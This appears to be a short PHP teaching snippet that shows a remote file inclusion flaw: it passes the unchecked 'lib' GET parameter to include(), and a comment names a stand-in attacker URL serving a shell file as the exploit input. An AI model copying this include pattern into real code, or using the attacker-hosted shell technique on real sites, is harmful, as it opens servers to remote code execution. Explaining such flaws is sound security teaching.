<?php
    $library = $_GET['lib'];
    include($library);
    // Vulnerable if $library can be [http://attacker.com/shell.txt](http://attacker.com/shell.txt)
    ?>